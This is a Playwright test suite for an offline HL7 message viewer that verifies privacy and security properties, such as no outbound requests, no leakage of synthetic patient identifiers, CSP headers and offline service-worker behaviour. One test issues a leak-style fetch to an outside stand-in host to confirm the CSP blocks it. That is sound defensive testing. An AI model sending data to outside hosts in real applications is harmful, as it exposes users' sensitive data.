import { expect, test, type Request } from '@playwright/test';

const MESSAGE = [
  'MSH|^~\\&|HIS|ZKH|LAB|ZKH|20261209101500||ADT^A04^ADT_A01|MSG0001|P|2.5.1',
  'EVN|A04|20261209101500',
  'PID|1||999999990^^^NLMINBIZA^NNNLD||Testpersoon^Uniek||19800101|F',
  'PV1|1|O',
].join('\r');
const SENSITIVE = ['999999990', 'Testpersoon', 'Uniek'];

test.describe('privacy guarantees', () => {
  test('no network request after the app is ready, also not when pasting', async ({
    page,
    baseURL,
  }) => {
    const all: Request[] = [];
    page.on('request', (r) => all.push(r));

    await page.goto('/');
    await expect(page.getByTestId('status')).toContainText(/2\.5\.1/);
    await page.waitForLoadState('networkidle');

    // Every request during load is a plain GET to our own origin.
    for (const r of all) {
      expect(new URL(r.url()).origin, r.url()).toBe(new URL(baseURL!).origin);
      expect(r.method(), r.url()).toBe('GET');
    }

    const after: Request[] = [];
    page.on('request', (r) => after.push(r));

    await page.getByTestId('hl7-input').fill(MESSAGE);
    await expect(page.getByTestId('preview-type')).toHaveText('ADT^A04');
    await page.getByRole('button', { name: /Voorbeeld laden|Load example/ }).click();
    await page.waitForTimeout(500);

    expect(after.map((r) => r.url())).toEqual([]);
    for (const r of all) {
      for (const s of SENSITIVE) expect(r.url() + (r.postData() ?? '')).not.toContain(s);
    }
    await expect(page.getByTestId('network-indicator')).toHaveAttribute('data-count', '0');
  });

  test('security headers are served and the CSP is never violated', async ({ page }) => {
    const violations: string[] = [];
    page.on('console', (m) => {
      if (m.type() === 'error' && /Content Security Policy|Trusted/i.test(m.text())) {
        violations.push(m.text());
      }
    });
    page.on('pageerror', (e) => violations.push(e.message));
    const response = await page.goto('/');
    const headers = response!.headers();
    expect(headers['content-security-policy']).toContain("connect-src 'self'");
    expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
    expect(headers['referrer-policy']).toBe('no-referrer');

    await expect(page.getByTestId('status')).toContainText(/2\.5\.1/);
    await page.getByTestId('hl7-input').fill(MESSAGE);
    await expect(page.getByTestId('preview-version')).toContainText('2.5.1');
    await page.evaluate(() => navigator.serviceWorker.ready);
    expect(violations).toEqual([]);
  });

  test('a request to another origin is blocked by the CSP', async ({ page }) => {
    await page.goto('/');
    const blocked = await page.evaluate(async () => {
      try {
        await fetch('https://example.org/leak?x=1');
        return false;
      } catch {
        return true;
      }
    });
    expect(blocked).toBe(true);
  });

  test('input field has spellcheck and autocomplete disabled', async ({ page }) => {
    await page.goto('/');
    const input = page.getByTestId('hl7-input');
    await expect(input).toHaveAttribute('spellcheck', 'false');
    await expect(input).toHaveAttribute('autocomplete', 'off');
  });
});

test.describe('ui', () => {
  test('switches language between Dutch and English', async ({ page }) => {
    await page.goto('/');
    await page.getByRole('combobox').selectOption('en');
    await expect(page.getByText('HL7 message', { exact: true })).toBeVisible();
    await page.getByRole('combobox').selectOption('nl');
    await expect(page.getByText('HL7-bericht', { exact: true })).toBeVisible();
  });

  test('shows a first look of the example message', async ({ page }) => {
    await page.goto('/');
    await page.getByRole('button', { name: /Voorbeeld laden|Load example/ }).click();
    await expect(page.getByTestId('preview-type')).toHaveText('ADT^A04');
    await expect(page.getByTestId('format')).toHaveText('HL7 v2');
  });
});

test.describe('offline', () => {
  test('works offline after the first visit (service worker)', async ({ page, context }) => {
    await page.goto('/');
    await expect(page.getByTestId('status')).toContainText(/2\.5\.1/);
    // Wait until precaching has finished, then reload so the service worker controls the page.
    await page.evaluate(() => navigator.serviceWorker.ready);
    await page.reload();
    await page.waitForFunction(() => navigator.serviceWorker.controller !== null);

    await context.setOffline(true);
    await page.reload();
    await expect(page.getByTestId('status')).toContainText(/2\.5\.1/);
    await page.getByRole('button', { name: /Voorbeeld laden|Load example/ }).click();
    await expect(page.getByTestId('preview-type')).toHaveText('ADT^A04');
  });
});
